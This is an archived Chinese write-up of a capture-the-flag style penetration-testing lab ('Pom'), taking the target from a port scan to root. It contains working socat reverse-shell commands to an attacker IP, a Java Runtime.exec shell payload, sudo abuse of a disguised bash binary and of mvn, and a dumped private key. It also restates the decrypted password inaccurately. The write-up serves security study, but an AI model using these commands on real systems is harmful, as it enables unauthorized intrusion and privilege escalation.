---
title: Pom[MazeSec]
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/PenTest_MazeSec_Pom
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: 利用RustScan发现55555端口暴露TLS shell，通过SSL私钥解密maven.meta文件获得用户密码，使用sudo- java横向移动并反弹shell，再借助bash程序提权至terra536用户，最后以Maven（mvn）命令获取root权限。
license: 版权归原作者所有
content_hash: sha256:5f194ccf2963611c986dab386b7f439dea8f69b97a6d442b1d0deab76c1e7f73
---

> **原文标题**：Pom[MazeSec]
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/PenTest_MazeSec_Pom>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 信息收集

cmd

```cmd
1rustscan -a 192.168.31.135 --ulimit 5000 -- -sV -sC
2.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
3| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
4| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
5`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
6The Modern Day Port Scanner.
7________________________________________
8: http://discord.skerritt.blog         :
9: https://github.com/RustScan/RustScan :
10 --------------------------------------
11Real hackers hack time ⌛
12
13[~] The config file is expected to be at "C:\\Users\\Administrator\\.rustscan.toml"
14Open 192.168.31.135:22
15Open 192.168.31.135:80
16Open 192.168.31.135:55555
17[~] Starting Script(s)
18[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -sV -sC" on ip 192.168.31.135
19Depending on the complexity of the script, results may take some time to appear.
20[~] Starting Nmap 7.98 ( https://nmap.org ) at 2026-05-01 17:47 +0800
21NSE: Loaded 158 scripts for scanning.
22NSE: Script Pre-scanning.
23NSE: Starting runlevel 1 (of 3) scan.
24Initiating NSE at 17:47
25Completed NSE at 17:47, 0.01s elapsed
26NSE: Starting runlevel 2 (of 3) scan.
27Initiating NSE at 17:47
28Completed NSE at 17:47, 0.00s elapsed
29NSE: Starting runlevel 3 (of 3) scan.
30Initiating NSE at 17:47
31Completed NSE at 17:47, 0.00s elapsed
32Initiating ARP Ping Scan at 17:47
33Scanning 192.168.31.135 [1 port]
34Completed ARP Ping Scan at 17:47, 1.42s elapsed (1 total hosts)
35Nmap scan report for 192.168.31.135 [host down, received no-response]
36NSE: Script Post-scanning.
37NSE: Starting runlevel 1 (of 3) scan.
38Initiating NSE at 17:47
39Completed NSE at 17:47, 0.00s elapsed
40NSE: Starting runlevel 2 (of 3) scan.
41Initiating NSE at 17:47
42Completed NSE at 17:47, 0.00s elapsed
43NSE: Starting runlevel 3 (of 3) scan.
44Initiating NSE at 17:47
45Completed NSE at 17:47, 0.00s elapsed
46Read data files from: D:\Nmap
47Note: Host seems down. If it is really up, but blocking our ping probes, try -Pn
48Nmap done: 1 IP address (0 hosts up) scanned in 2.26 seconds
49           Raw packets sent: 2 (56B) | Rcvd: 0 (0B)
```

55555 端口是直接暴露的 TLS shell，已经以 mav1234 用户身份登录

bash

```bash
1┌──(root㉿kali)-[~]
2└─# openssl s_client -quiet -connect $IP:55555 2>/dev/null
3sh-5.2$ id
4id
5uid=1000(mav1234) gid=1000(mav1234) groups=1000(mav1234)
6sh-5.2$ ls
7ls
8journel   user.txt
9sh-5.2$ cat user.txt
10cat user.txt
11flag{user-f823e147843dd5b23f0ac9d243ae12fb}
12sh-5.2$
```

# 横向移动到 qc2000

读取当前目录下的另一个文件

bash

```bash
1sh-5.2$ cat journel
2I’ve encrypted my secret with my key. No one else can read it now. It’s safely hidden away:)
```

检查 SUID 文件

bash

```bash
1sh-5.2$ find / -perm -4000 -o -perm -2000 2>/dev/null
2/home/mav1234/.local
3/bin/bbsuid
4/usr/bin/expiry
5/usr/bin/chsh
6/usr/bin/chage
7/usr/bin/passwd
8/usr/bin/gpasswd
9/usr/bin/sudo
10/usr/bin/chfn
11/usr/sbin/unix_chkpwd
12/usr/sbin/suexec
13/var/lib/caddy
14/var/log/apache2
```

发现隐藏文件夹 `/home/mav1234/.local`

bash

```bash
1sh-5.2$ ls -la
2total 20
3drwxr-sr-x    2 mav1234  mav1234       4096 Feb 26 15:48 .
4drwx------    4 mav1234  mav1234       4096 May  1 21:25 ..
5-rw-r--r--    1 mav1234  mav1234        512 Feb 26 15:48 maven.meta
6-rw-------    1 mav1234  mav1234       5285 Feb 26 15:20 ssl.pem
```

`journel` 说用 key 加密了 secret，推测 `ssl.pem` 是解密 `maven.meta` 的 key

bash

```bash
1sh-5.2$ cat /home/mav1234/.local/ssl.pem
2-----BEGIN PRIVATE KEY-----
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
52THu1nOeMB4vEAtMz7uFtRkDCDCOPiw==
53-----END PRIVATE KEY-----
54-----BEGIN CERTIFICATE-----
55MIIFoTCCA4mgAwIBAgIUVLyuh/l5EdN2c47Y0L//ePAO7GYwDQYJKoZIhvcNAQEL
56BQAwYDELMAkGA1UEBhMCVVMxDjAMBgNVBAgMBVN0YXRlMQ0wCwYDVQQHDARDaXR5
57MQ4wDAYDVQQKDAVNYXZlbjEOMAwGA1UECwwFUHJveHkxEjAQBgNVBAMMCWxvY2Fs
58aG9zdDAeFw0yNjAyMjYwNzIwNDhaFw0zNjAyMjQwNzIwNDhaMGAxCzAJBgNVBAYT
59AlVTMQ4wDAYDVQQIDAVTdGF0ZTENMAsGA1UEBwwEQ2l0eTEOMAwGA1UECgwFTWF2
60ZW4xDjAMBgNVBAsMBVByb3h5MRIwEAYDVQQDDAlsb2NhbGhvc3QwggIiMA0GCSqG
61SIb3DQEBAQUAA4ICDwAwggIKAoICAQDylEQQUsAPSo6YTElEnKXxIQ6utctm6EVM
62sh-5.2$ cat ssl.pem
63-----BEGIN PRIVATE KEY-----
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
113THu1nOeMB4vEAtMz7uFtRkDCDCOPiw==
114-----END PRIVATE KEY-----
115-----BEGIN CERTIFICATE-----
116MIIFoTCCA4mgAwIBAgIUVLyuh/l5EdN2c47Y0L//ePAO7GYwDQYJKoZIhvcNAQEL
117BQAwYDELMAkGA1UEBhMCVVMxDjAMBgNVBAgMBVN0YXRlMQ0wCwYDVQQHDARDaXR5
118MQ4wDAYDVQQKDAVNYXZlbjEOMAwGA1UECwwFUHJveHkxEjAQBgNVBAMMCWxvY2Fs
119aG9zdDAeFw0yNjAyMjYwNzIwNDhaFw0zNjAyMjQwNzIwNDhaMGAxCzAJBgNVBAYT
120AlVTMQ4wDAYDVQQIDAVTdGF0ZTENMAsGA1UEBwwEQ2l0eTEOMAwGA1UECgwFTWF2
121ZW4xDjAMBgNVBAsMBVByb3h5MRIwEAYDVQQDDAlsb2NhbGhvc3QwggIiMA0GCSqG
122SIb3DQEBAQUAA4ICDwAwggIKAoICAQDylEQQUsAPSo6YTElEnKXxIQ6utctm6EVM
1237AZKMb8FpkRymjIwHXnchsIClpzxVnone92ZP8APFhkXGTU9JQhc4Zk5KPYgRQMw
124pLvZj8vqM5b3Vr8/3K7pAeUW9b2cB6deg28AQBviUEMJM1ZhMfIlnZh7reBx5GI+
1256HvRVlD5Xg73zFdvj+JLX9QRLEaUWKIEs35wwEyNp99aXQVoTGmPfvUOP8IejpBa
126DA/YD/1JMqiUOyxlVg48pNaNcItvPDJ63PuueXHXReTF47E+ly0uC1GPZJiVfmQR
127Y6M+Rawsl0gc12xEpbybU+ZKwXdXLbOESHf1HEFYaSLt/AsvhuS+U6A1S8OWzcJD
128PMaa+Na4lks40ThhIbL5gpNNvLAVnGqSrN/XdQxXEqMnrGu6nju0260eWvcyl7qZ
129Z/YEbguuNMs643fkxaDG9P323ZE4BmKevLA3b062Vmjd0AmvPTKFw2GY6AY1XdIP
1309EHSePaTA1KgXaowUBybK+gnOFUWWjI6ngWLUQjO+nCinMjlgG/URYHPIybdYTBv
131PS2aQ18tYPKlCdoQNvWEhIYYKroKpfr3WHANuAySJfp5OmcGz9p5EOTU0oOl0LSq
132C42zck1eWT/qLDppvJrrqxCS/x1k2SplkQx50ohnkwr0MtaNDFqm1HJDfnSGliHM
133GYSliYwgDwIDAQABo1MwUTAdBgNVHQ4EFgQU9/xnvtfBkD4TGxnNgjoDSQXG1tAw
134HwYDVR0jBBgwFoAU9/xnvtfBkD4TGxnNgjoDSQXG1tAwDwYDVR0TAQH/BAUwAwEB
135/zANBgkqhkiG9w0BAQsFAAOCAgEAuOVYZ8E3uOVBdnMrUQuGDFP6ZNGvyAmNMp84
1362QxL8g8r8K5SNo/JHhBf8CkY2BJG15l01/Ic6g56DqzTsQjfmwQAjfnqVWyHwcp9
137KSj9XdE3V39QO1ZGgICStAW0n3TXAa1jRn+GHcz7SZyTB9jGOqh1aAOrAH6/Rsdf
138XBsBpesbeMAHhD2oJdMl45Bkl3dW8FruNP/CAde8vpPR0AQmsHy/2a5m7dcsCK39
139JgroLyhPJGFdHi698agrn5d1vNwzpfQRmu9Iw6Bk/0W5U8jlFYMZu+fK2rzA06o6
14096GZumbchDHhsi7Ajoa+RYTEXqbyU9a2KDnm3OZC5R5WQY/d+BVnjRmefPWv8kqa
1415gJ0FGoYCMiR8PY0dpH9wKm4IwxsQAIOe3S2VuEaI6ceRO7Yq/FS31addb+B3UjV
142pWm7+WDDjsEKXY7jxjqWk7Lq3Rh1bTMDR4fxFVhXLish3vQfDA8xSZrGCRaqurwM
143AzjwR2b2GkKVaUVgMJ/8W1kupoJAjr63JIhzmCz3Ciq9/uwgpLFqHhMn1ooBKToU
144rWXPT5PXKEFHODfP+uj9NP8aTxrevJ1SCX7e0S6UO61J0Zjmk7jY+L6ke5blKGiV
1459NYsvoozjwwRKzAxR95V8TVCy4gNa5ViLG6FcXQ1hLDdfMfRTfuMrYvTtiqhWVvd
146TgrwK04=
147-----END CERTIFICATE-----
```

`ssl.pem` 里包含私钥和证书，而这个证书的 Subject 和 Issuer 都是 `Maven` / `Proxy`，和 `maven.meta` 文件名呼应

bash

```bash
1sh-5.2$ openssl pkeyutl -decrypt -inkey /home/mav1234/.local/ssl.pem -in /home/mav1234/.local/maven.meta 2>&1
2MvxPf8yCB8lxXk5A
```

得到 `mav1234` 的密码 `MvxPf8yCB8lxXk5Ash`

bash

```bash
1sh-5.2$ sudo -l
2[sudo] password for mav1234:
3Matching Defaults entries for mav1234 on Pom:
4
5    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin
6
7Runas and Command-specific defaults for mav1234:
8    Defaults!/usr/sbin/visudo env_keep+="SUDO_EDITOR EDITOR VISUAL"
9
10User mav1234 may run the following commands on Pom:
11    (qc2000) PASSWD: /usr/bin/java
```

发现可以用 `sudo -u qc2000 /usr/bin/java` 来以 `qc2000` 用户执行 Java，Java 可以执行系统命令，用它来获得 `qc2000` 的 shell

利用 Java 横向到 `qc2000`，用 socat 做 PTY 反弹 shell

bash

```bash
1sh-5.2$ echo 'public class Rev { public static void main(String[] args) throws Exception { Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", "socat tcp:192.168.31.58:4444 exec:/bin/sh,pty,stderr,setsid,sigint,sane"}); p.waitFor(); } }' > /tmp/Rev.java
2sh-5.2$ sudo -u qc2000 /usr/bin/java /tmp/Rev.java
```

bash

```bash
1┌──(root㉿kali)-[~]
2└─# socat file:`tty`,raw,echo=0 tcp-listen:4444
3sh-5.2$ id
4uid=1001(qc2000) gid=1001(qc2000) groups=1001(qc2000)
```

# 横向移动到 terra536

bash

```bash
1sh-5.2$ sudo -l
2Matching Defaults entries for qc2000 on Pom:
3
4    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin
5
6Runas and Command-specific defaults for qc2000:
7    Defaults!/usr/sbin/visudo env_keep+="SUDO_EDITOR EDITOR VISUAL"
8
9User qc2000 may run the following commands on Pom:
10    (terra536) NOPASSWD: /home/terra536/ln
```

发现 `qc2000` 可以以 `terra536` 身份无密码执行 `/home/terra536/ln`，先看看这个 `ln` 是什么：

bash

```bash
1sh-5.2$ sudo -u terra536 /home/terra536/ln --help 2>&1
2GNU bash, version 5.2.37(1)-release-(x86_64-alpine-linux-musl)
3Usage:  /home/terra536/ln [GNU long option] [option] ...
4        /home/terra536/ln [GNU long option] [option] script-file ...
5GNU long options:
6        --debug
7        --debugger
8        --dump-po-strings
9        --dump-strings
10        --help
11        --init-file
12        --login
13        --noediting
14        --noprofile
15        --norc
16        --posix
17        --pretty-print
18        --rcfile
19        --restricted
20        --verbose
21        --version
22Shell options:
23        -ilrsD or -c command or -O shopt_option         (invocation only)
24        -abefhkmnptuvxBCEHPT or -o option
25Type `/home/terra536/ln -c "help set"' for more information about shell options.
26Type `/home/terra536/ln -c help' for more information about shell builtin commands.
27Use the `bashbug' command to report bugs.
28
29bash home page: <http://www.gnu.org/software/bash>
30General help using GNU software: <http://www.gnu.org/gethelp/>
```

发现它指向了一个 bash shell 程序，这意味着可以用 `sudo -u terra536 /home/terra536/ln` 执行任意 bash 命令

用 socat 反弹一个 `terra536` 的 shell

bash

```bash
1sh-5.2$ sudo -u terra536 /home/terra536/ln -c "socat tcp:192.168.31.58:4445 exec:/bin/sh,pty,stderr,setsid,sigint,sane"
```

bash

```bash
1┌──(root㉿kali)-[~]
2└─# socat file:`tty`,raw,echo=0 tcp-listen:4445
3sh-5.2$ id
4uid=1002(terra536) gid=1002(terra536) groups=1002(terra536)
```

# 提权

bash

```bash
1sh-5.2$ sudo -l
2Matching Defaults entries for terra536 on Pom:
3
4    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin
5
6Runas and Command-specific defaults for terra536:
7    Defaults!/usr/sbin/visudo env_keep+="SUDO_EDITOR EDITOR VISUAL"
8
9User terra536 may run the following commands on Pom:
10    (ALL) NOPASSWD: /usr/bin/mvn
```

发现 `terra536` 可以以 `root` 身份无密码执行 `/usr/bin/mvn`，尝试用它提权到 root：

bash

```bash
1sh-5.2$ sudo /usr/bin/mvn -q exec:exec -Dexec.executable=/bin/sh -Dexec.args="-c 'socat tcp:192.168.31.58:4446 exec:/bin/sh,pty,stderr,setsid,sigint,sane'"
2[ERROR] Failed to execute goal org.codehaus.mojo:exec-maven-plugin:3.6.3:exec (default-cli): Goal requires a project to execute but there is no POM in this directory (/home/mav1234/.local). Please verify you invoked Maven from the correct directory. -> [Help 1]
3[ERROR]
4[ERROR] To see the full stack trace of the errors, re-run Maven with the -e switch.
5[ERROR] Re-run Maven using the -X switch to enable full debug logging.
6[ERROR]
7[ERROR] For more information about the errors and possible solutions, please read the following articles:
8[ERROR] [Help 1] http://cwiki.apache.org/confluence/display/MAVEN/MissingProjectException
```

发现失败了，Maven 需要从有 POM 的目录运行

bash

```bash
1sh-5.2$ cd /dev/shm
2sh-5.2$ cat > pom.xml << 'EOF'
3<project>
4  <modelVersion>4.0.0</modelVersion>
5  <groupId>exploit</groupId>
6  <artifactId>exploit</artifactId>
7  <version>1</version>
8</project>
9EOF
10sh-5.2$ sudo /usr/bin/mvn -q exec:exec -Dexec.executable=/bin/sh -Dexec.args="-c 'socat tcp:192.168.31.58:4446 exec:/bin/sh,pty,stderr,setsid,sigint,sane'"
```

bash

```bash
1┌──(root㉿kali)-[~]
2└─# socat file:`tty`,raw,echo=0 tcp-listen:4446
3sh-5.2# id
4uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)
5sh-5.2# cat /root/root.txt
6flag{root-4a29b2f65b40052a804c0cc4afb906bd}
```
